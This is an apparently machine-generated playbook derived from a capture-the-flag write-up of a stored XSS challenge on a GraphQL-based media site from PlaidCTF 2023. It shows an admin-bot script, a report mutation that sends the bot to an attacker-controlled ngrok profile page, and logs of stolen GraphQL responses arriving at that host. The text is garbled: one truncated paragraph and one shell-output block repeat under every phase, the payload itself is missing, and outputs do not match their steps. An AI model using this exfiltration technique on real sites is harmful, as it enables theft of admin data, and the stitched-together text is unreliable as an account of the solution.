# Davy Jones' Putlocker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-575C0DCE1FE0CA33`
> Repository: siunam321/CTF-Writeups
> Original path: PlaidCTF-2023/web/Davy-Jones-Putlocker/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PlaidCTF-2023/web/Davy-Jones-Putlocker/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** PlaidCTF 2023
**Difficulty:** 

## Description

350 Points / 67 Solves Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Concept

350 Points / 67 Solves Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Objective

Reproduce the documented solution for Davy Jones' Putlocker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: We can run that web server locally via docker-compose: Note: To run it locally, you must modify PUBLIC_HOST and HOST environment variable to a publicly-accessible host, you can do that via Ngrok port forwarding: yml PUBLIC_HOST: ${HOST:-987a-{Redacted}.ngrok-free.app} [...] HOST=${HOST:-987a-{Redacted}.ngrok-free.app} Home page: In here, the web application is a media piracy website, which provides free comedy and fantasy series. Let's click on the "Ove

Documented artifact:
{
  "query": "mutation { flag }"
}

**Expected:** ┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|13:59:35(HKT)]
└> file new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz 
new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz: gzip compressed data, last modified: Sat Apr 15 00:33:17 2023, from Unix, original size modulo 2^32 6245376
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|13:59:37(HKT)]
└> tar -xf new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz 
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|14:00:06(HKT)]
└> ls -lah part1/
total 284K
drwxr-xr-x 6 siunam nam 4.0K Apr 11 09:32 .
drwxr-xr-x 3 siunam nam 4.0K Apr 15 14:00 ..
-rw-r--r-- 1 siunam nam  947 Apr 15 06:59 docker-compose.yml
-rw-r--r-- 1 siunam nam  134 Mar 14 10:03 .editorconfig
-rw-r--r-- 1 siunam nam 2.5K Mar 14 10:04 .eslintrc.js
-rw-r--r-- 1 siunam
...
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs/part1)-[2023.04.15|14:09:40(HKT)]
└> sudo docker-compose up --build
[...]
...
[...]
const Flag = process.env["FLAG"] ?? "<REDAC

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: We can run that web server locally via docker-compose: Note: To run it locally, you must modify PUBLIC_HOST and HOST environment variable to a publicly-accessible host, you can do that via Ngrok port forwarding: yml PUBLIC_HOST: ${HOST:-987a-{Redacted}.ngrok-free.app} [...] HOST=${HOST:-987a-{Redacted}.ngrok-free.app} Home page: In here, the web application is a media piracy website, which provides free comedy and fantasy series. Let's click on the "Ove

```ts
import puppeteer from "puppeteer";

const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD ?? "password";
const PUBLIC_HOST = process.env.PUBLIC_HOST ?? "client";
const PUBLIC_PORT = process.env.PUBLIC_PORT ?? "80";

export async function checkUrl(url: string) {
	if (!url.startsWith("http://") && !url.startsWith("https://")) {
		throw new Error("Invalid URL");
	}

	const browser = await puppeteer.launch({
		executablePath: "/usr/bin/chromium",
		headless: true,
		args: [
			"--no-sandbox",
			"--disable-setuid-sandbox",
			"--js-flags=--noexpose_wasm,--jitless",
		]
	});

	try {
		console.log("[checkUrl] Logging in...");
		const loginPage = await browser.newPage();
		await loginPage.goto(`http://${PUBLIC_HOST}:${PUBLIC_PORT}/login`);
		await loginPage.type("input[placeholder='Username']", "admin");
		await loginPage.type("input[placeholder='Password']", ADMIN_PASSWORD);
		await loginPage.click("input[type='submit']");
		await new Promise((resolve) => setTimeout(resolve, 2000));
		await loginPage.close();

		console.log("[checkUrl] Going to " + url + "...");
		const page = await browser.newPage();
		await page.goto(url);
		await new Promise((resolve) => setTimeout(resolve, 10000));
		await page.close();
	} catch (error) {
		console.error("[checkUrl] Error: ", error);
		throw new Error("Failed to check URL");
	} finally {
		console.log("[checkUrl] Tearing down...");
		await browser.close();
	}
}
```

**Expected:** ┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|13:59:35(HKT)]
└> file new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz 
new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz: gzip compressed data, last modified: Sat Apr 15 00:33:17 2023, from Unix, original size modulo 2^32 6245376
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|13:59:37(HKT)]
└> tar -xf new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz 
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|14:00:06(HKT)]
└> ls -lah part1/
total 284K
drwxr-xr-x 6 siunam nam 4.0K Apr 11 09:32 .
drwxr-xr-x 3 siunam nam 4.0K Apr 15 14:00 ..
-rw-r--r-- 1 siunam nam  947 Apr 15 06:59 docker-compose.yml
-rw-r--r-- 1 siunam nam  134 Mar 14 10:03 .editorconfig
-rw-r--r-- 1 siunam nam 2.5K Mar 14 10:04 .eslintrc.js
-rw-r--r-- 1 siunam
...
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs/part1)-[2023.04.15|14:09:40(HKT)]
└> sudo docker-compose up --build
[...]
...
[...]
const Flag = process.env["FLAG"] ?? "<REDAC

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: We can run that web server locally via docker-compose: Note: To run it locally, you must modify PUBLIC_HOST and HOST environment variable to a publicly-accessible host, you can do that via Ngrok port forwarding: yml PUBLIC_HOST: ${HOST:-987a-{Redacted}.ngrok-free.app} [...] HOST=${HOST:-987a-{Redacted}.ngrok-free.app} Home page: In here, the web application is a media piracy website, which provides free comedy and fantasy series. Let's click on the "Ove

```ts
import { micromark } from "micromark";

export function renderHtml(content: string): string {
	return micromark(content);
}
```

**Expected:** ┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|13:59:35(HKT)]
└> file new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz 
new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz: gzip compressed data, last modified: Sat Apr 15 00:33:17 2023, from Unix, original size modulo 2^32 6245376
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|13:59:37(HKT)]
└> tar -xf new-putlocker-dubs.310fe268c77d9f240661fd2679ce2ed29c50bc39d4c9f69d1fd9e92f429d0502.tar.gz 
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs)-[2023.04.15|14:00:06(HKT)]
└> ls -lah part1/
total 284K
drwxr-xr-x 6 siunam nam 4.0K Apr 11 09:32 .
drwxr-xr-x 3 siunam nam 4.0K Apr 15 14:00 ..
-rw-r--r-- 1 siunam nam  947 Apr 15 06:59 docker-compose.yml
-rw-r--r-- 1 siunam nam  134 Mar 14 10:03 .editorconfig
-rw-r--r-- 1 siunam nam 2.5K Mar 14 10:04 .eslintrc.js
-rw-r--r-- 1 siunam
...
┌[siunam♥earth]-(~/ctf/PlaidCTF-2023/web/Davy-Jones'-Putlocker/Dubs/part1)-[2023.04.15|14:09:40(HKT)]
└> sudo docker-compose up --build
[...]
...
[...]
const Flag = process.env["FLAG"] ?? "<REDAC

### exploitation: Exploitation

Now, we need to build a payload that fetches the flag, which is the GrahpQL endpoint's flag mutation query. XSS Payload: Note: I tried to use element, but it wouldn't work for me, weird. When someone visit our user profile, it'll send a request to GrahpQL endpoint, which should returns the flag if the user is admin. Finally, exfiltrate the flag to our controlled environment. Nice! Now, we need to send our user profile URL to the report GrahpQL endpoint! Note: Anyone can view users' profile. Grah

Documented artifact:

**Expected:** { "query": "mutation { report(url: \"https://987a-{Redacted}.ngrok-free.app/user/bd349a2a-5040-433e-be47-d1b5a84edb2f\") }" }
...
[...]
const result = await login();
if (result.data?.login !== undefined) {
    localStorage.setItem("token", result.data.login);
    navigate("/");
    await client.resetStore();
}
[...]

### exploitation: Exploitation (command 2)

Now, we need to build a payload that fetches the flag, which is the GrahpQL endpoint's flag mutation query. XSS Payload: Note: I tried to use element, but it wouldn't work for me, weird. When someone visit our user profile, it'll send a request to GrahpQL endpoint, which should returns the flag if the user is admin. Finally, exfiltrate the flag to our controlled environment. Nice! Now, we need to send our user profile URL to the report GrahpQL endpoint! Note: Anyone can view users' profile. Grah

Documented artifact:
client_1    | {target_ip} - - [15/Apr/2023:14:39:23 +0000] "GET /?d={%22errors%22:[{%22message%22:%22Not%20logged%20in%22,%22locations%22:[{%22line%22:1,%22column%22:12}],%22path%22:[%22flag%22],%22extensions%22:{%22code%22:%22INTERNAL_SERVER_ERROR%22}}],%22data%22:{%22flag%22:null}} HTTP/1.1" 200 366 "https://987a-{Redacted}.ngrok-free.app/user/bd349a2a-5040-433e-be47-d1b5a84edb2f" "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0" "{Redacted}"

**Expected:** { "query": "mutation { report(url: \"https://987a-{Redacted}.ngrok-free.app/user/bd349a2a-5040-433e-be47-d1b5a84edb2f\") }" }
...
[...]
const result = await login();
if (result.data?.login !== undefined) {
    localStorage.setItem("token", result.data.login);
    navigate("/");
    await client.resetStore();
}
[...]

### exploitation: Exploitation (command 3)

Now, we need to build a payload that fetches the flag, which is the GrahpQL endpoint's flag mutation query. XSS Payload: Note: I tried to use element, but it wouldn't work for me, weird. When someone visit our user profile, it'll send a request to GrahpQL endpoint, which should returns the flag if the user is admin. Finally, exfiltrate the flag to our controlled environment. Nice! Now, we need to send our user profile URL to the report GrahpQL endpoint! Note: Anyone can view users' profile. Grah

Documented artifact:
client_1    | {target_ip} - - [15/Apr/2023:14:43:54 +0000] "GET /?d={%22errors%22:[{%22message%22:%22Not%20logged%20in%22,%22locations%22:[{%22line%22:1,%22column%22:12}],%22path%22:[%22flag%22],%22extensions%22:{%22code%22:%22INTERNAL_SERVER_ERROR%22}}],%22data%22:{%22flag%22:null}} HTTP/1.1" 200 366 "https://987a-{Redacted}.ngrok-free.app/user/bd349a2a-5040-433e-be47-d1b5a84edb2f" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/112.0.5615.49 Safari/537.36" "{Redacted}"

**Expected:** { "query": "mutation { report(url: \"https://987a-{Redacted}.ngrok-free.app/user/bd349a2a-5040-433e-be47-d1b5a84edb2f\") }" }
...
[...]
const result = await login();
if (result.data?.login !== undefined) {
    localStorage.setItem("token", result.data.login);
    navigate("/");
    await client.resetStore();
}
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `PlaidCTF-2023/web/Davy-Jones-Putlocker/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PlaidCTF-2023/web/Davy-Jones-Putlocker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
